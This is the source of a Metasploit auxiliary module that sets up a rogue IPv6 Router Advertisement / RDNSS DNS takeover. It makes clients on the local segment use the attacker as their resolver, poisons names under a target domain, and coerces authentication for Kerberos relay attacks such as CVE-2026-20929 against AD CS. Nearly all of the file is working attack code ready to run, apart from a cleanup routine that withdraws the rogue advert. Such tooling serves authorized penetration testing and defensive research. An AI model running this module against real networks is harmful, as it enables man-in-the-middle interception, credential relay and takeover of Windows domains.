##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Capture
  include Msf::Exploit::Remote::Ipv6
  include Msf::Exploit::Remote::DNS::Client
  include Msf::Exploit::Remote::DNS::Server
  include Msf::Exploit::Remote::DNS::NamePoisoner
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'IPv6 Router Advertisement DNS Takeover (RDNSS IPv6 DNS coercion)',
        'Description' => %q{
          This module runs a rogue IPv6 router that advertises the attacker as the
          recursive DNS server (RDNSS, RFC 8106) inside Router Advertisements, and a
          paired DNS server that poisons names under a target domain to point at the
          attacker while transparently forwarding all other lookups so the victim
          stays functional.

          It is the Router Advertisement equivalent of the mitm6 DHCPv6 DNS
          takeover: instead of answering DHCPv6 Solicits, it multicasts RAs
          carrying an RDNSS option, which modern Windows (and other RFC 8106
          clients) adopt as their IPv6 resolver. It also listens for Router
          Solicitations and replies with a unicast RA immediately, so a client is
          coerced the moment it boots or refreshes rather than waiting for the next
          unsolicited advertisement. By default the RA does not claim to be a
          default router (router lifetime 0), so routing is left untouched and only
          DNS is taken over.

          Once a client resolves a target service through the attacker, it can be
          coerced into authenticating to the attacker. Paired with a Kerberos relay
          target (for example ESC8 AD CS web enrollment), this is a native coercion
          half of the Kerberos relay via DNS technique (CVE-2026-20929), removing
          the dependency on external tooling such as mitm6.

          IPv6 is preferred by Windows over IPv4, so becoming the client's IPv6 DNS
          server is enough to intercept its name resolution even on IPv4 networks.
          Layer 2 adjacency (same segment) and root privileges to inject raw
          packets are required.
        },
        'Author' => [
          'Pushpender Rathore' # native RA/RDNSS + DNS coercion
        ],
        'License' => MSF_LICENSE,
        'DisclosureDate' => '2026-01-13',
        'References' => [
          ['CVE', '2026-20929'],
          ['URL', 'https://www.rfc-editor.org/rfc/rfc8106'],
          ['URL', 'https://github.com/dirkjanm/mitm6'],
          ['ATT&CK', Mitre::Attack::Technique::T1557_ADVERSARY_IN_THE_MIDDLE]
        ],
        'Actions' => [
          [ 'Service', { 'Description' => 'Run the RA/RDNSS and DNS takeover services' } ]
        ],
        'PassiveActions' => [ 'Service' ],
        'DefaultAction' => 'Service',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS],
          'Reliability' => []
        }
      )
    )

    # TARGET_DOMAIN, TARGET_HOSTS, SPOOF_IP6 and RELAY_CNAME come from the shared
    # DNS::NamePoisoner mixin; INTERFACE/SMAC/SHOST come from the Ipv6 mixin.
    register_options(
      [
        OptInt.new('RA_INTERVAL', [ true, 'Seconds between unsolicited Router Advertisements.', 30 ]),
        OptBool.new('RESPOND_TO_SOLICITS', [ true, 'Also reply to Router Solicitations with an immediate unicast RA.', true ]),
        OptBool.new('ADVERTISE_SEARCH_DOMAIN', [ true, 'Advertise TARGET_DOMAIN as a DNS search list (DNSSL) to steer short-name resolution.', true ]),
        OptBool.new('BECOME_ROUTER', [ true, 'Also advertise as the default router (router lifetime > 0). Off by default for a DNS-only takeover.', false ])
      ]
    )
  end

  def run
    validate_ipv6!(datastore['SPOOF_IP6'], 'SPOOF_IP6')
    fail_with(Failure::BadConfig, 'RA_INTERVAL must be >= 1') if datastore['RA_INTERVAL'] < 1
    check_pcaprub_loaded

    start_service
    print_status("DNS server started, poisoning names under #{datastore['TARGET_DOMAIN']} -> #{poison_description}")

    start_ra_service
    print_status("Advertising #{datastore['SPOOF_IP6']} as the IPv6 DNS server via Router Advertisements every #{datastore['RA_INTERVAL']}s")
    print_status('Responding to Router Solicitations with an immediate unicast RA') if datastore['RESPOND_TO_SOLICITS']

    service.wait if service
  rescue Rex::BindFailed => e
    print_error("Failed to bind the DNS service socket: #{e.message}")
  end

  def cleanup
    super
    # Stop the advertiser first so the withdrawal below is the only thing
    # touching the pcap handle (injection is otherwise serialised on the
    # service thread). Thread#kill is asynchronous, so join with a bounded
    # timeout to ensure the service loop has actually exited before we
    # start injecting; otherwise an in-flight unsolicited RA (lifetime
    # 0xFFFFFFFF) or a reply to a client's post-withdrawal Router
    # Solicitation can race the withdrawal and re-pin the rogue entry.
    # The rescue is required because Thread#join re-raises any uncaught
    # exception the service thread died with on its own (pcaprub errors,
    # interface going down, etc.), which would otherwise skip the
    # withdrawal and close_pcap below and leave clients poisoned.
    @ra_thread&.kill
    begin
      @ra_thread&.join(2)
    rescue StandardError => e
      print_error("RA service thread exited with error: #{e}; continuing cleanup to withdraw the rogue entry")
    end
    @ra_thread = nil

    # Best-effort teardown: tell clients to drop the rogue RDNSS entry now
    # instead of leaving them pointed at us for the RDNSS lifetime. The
    # advertised lifetime is effectively infinite, so without this a coerced
    # client keeps using a dead resolver after the job stops. Not guaranteed
    # (a hard kill skips cleanup), but strictly better than leaving it.
    send_ra_withdrawal if @ra_pcap_open

    close_pcap if @ra_pcap_open
    @ra_pcap_open = false
  end

  private

  def start_ra_service
    interface = datastore['INTERFACE'] || ipv6_interface

    @ra_smac = datastore['SMAC'].presence || begin
      get_mac(interface)
    rescue StandardError => e
      fail_with(Failure::BadConfig, "Cannot get MAC address for interface #{interface}: #{e}")
    end

    @ra_shost = datastore['SHOST'].presence || ipv6_link_address('INTERFACE' => interface)
    fail_with(Failure::BadConfig, "Could not determine a link-local source address for #{interface}; set SHOST") if @ra_shost.to_s.empty?

    @ra_domains = datastore['ADVERTISE_SEARCH_DOMAIN'] ? [datastore['TARGET_DOMAIN']] : []
    @ra_router_lifetime = datastore['BECOME_ROUTER'] ? 1800 : 0

    # Unsolicited RA is the same packet every time; solicited replies are built
    # per client so they can be unicast back.
    unsolicited = build_ra_dns_packet

    open_opts = { 'INTERFACE' => interface, 'ARPCAP' => false }
    # Only Router Solicitations (ICMPv6 type 133) need to reach the read loop.
    open_opts['FILTER'] = 'icmp6 and ip6[40] == 133' if datastore['RESPOND_TO_SOLICITS']

    begin
      open_pcap(open_opts)
    rescue StandardError => e
      fail_with(Failure::BadConfig, "Cannot open pcap on interface #{interface}: #{e}")
    end
    @ra_pcap_open = true

    @ra_thread = framework.threads.spawn('IPv6-RA-Service', false) { ra_service_loop(unsolicited) }
  end

  # Single capture thread: multicast an unsolicited RA on the interval while
  # answering Router Solicitations immediately. Using one thread keeps all pcap
  # access serialised on the same handle.
  def ra_service_loop(unsolicited)
    interval = datastore['RA_INTERVAL'].to_i
    respond = datastore['RESPOND_TO_SOLICITS']
    last_unsolicited = 0

    loop do
      now = Time.now.to_i
      if now - last_unsolicited >= interval
        inject(unsolicited.to_s)
        last_unsolicited = now
      end

      handled = respond && handle_router_solicitation(capture.next)
      Rex.sleep(0.1) unless handled
    end
  end

  # Parse a captured frame; if it is a Router Solicitation, reply with an RA
  # (unicast to the solicitor, or multicast when its source is unspecified).
  # Returns true when a solicitation was answered.
  def handle_router_solicitation(bytes)
    return false if bytes.nil?

    begin
      pkt = PacketFu::Packet.parse(bytes)
    rescue StandardError
      return false
    end
    return false unless ipv6_router_solicitation?(pkt)

    dst_mac, dst_addr = ipv6_solicited_ra_target(pkt.eth_saddr, pkt.ipv6_saddr)
    inject(build_ra_dns_packet(dst_mac: dst_mac, dst_addr: dst_addr).to_s)
    print_good("Answered Router Solicitation from #{pkt.eth_saddr} (#{pkt.ipv6_saddr}) -> RDNSS #{datastore['SPOOF_IP6']}")
    true
  end

  def build_ra_dns_packet(dst_mac: '33:33:00:00:00:01', dst_addr: 'ff02::1', router_lifetime: @ra_router_lifetime, dns_lifetime: 0xFFFFFFFF)
    ipv6_build_ra_dns_packet(
      @ra_smac,
      [datastore['SPOOF_IP6']],
      shost: @ra_shost,
      domains: @ra_domains,
      router_lifetime: router_lifetime,
      dns_lifetime: dns_lifetime,
      dst_mac: dst_mac,
      dst_addr: dst_addr
    )
  end

  # Multicast a final RA that zeroes the RDNSS (and router) lifetime so clients
  # stop using us as their resolver as soon as the job ends. Sent a few times
  # because RAs are unacknowledged multicast and can be dropped. pcap_inject
  # can return a negative error code without raising on non-Windows pcaprub,
  # so a negative return is treated as a failed send rather than silently
  # reported as success.
  def send_ra_withdrawal
    withdrawal = build_ra_dns_packet(router_lifetime: 0, dns_lifetime: 0)
    send_failed = false
    3.times do
      result = inject(withdrawal.to_s)
      send_failed ||= result.is_a?(Integer) && result.negative?
      Rex.sleep(0.1)
    end
    if send_failed
      print_error('Could not send RA withdrawal on cleanup: pcap injection returned an error. Clients may retain the rogue resolver entry.')
    else
      print_status("Withdrew the rogue RDNSS advertisement (RDNSS lifetime 0) for #{datastore['SPOOF_IP6']}")
    end
  rescue StandardError => e
    print_error("Could not send RA withdrawal on cleanup: #{e}. Clients may retain the rogue resolver entry.")
  end
end
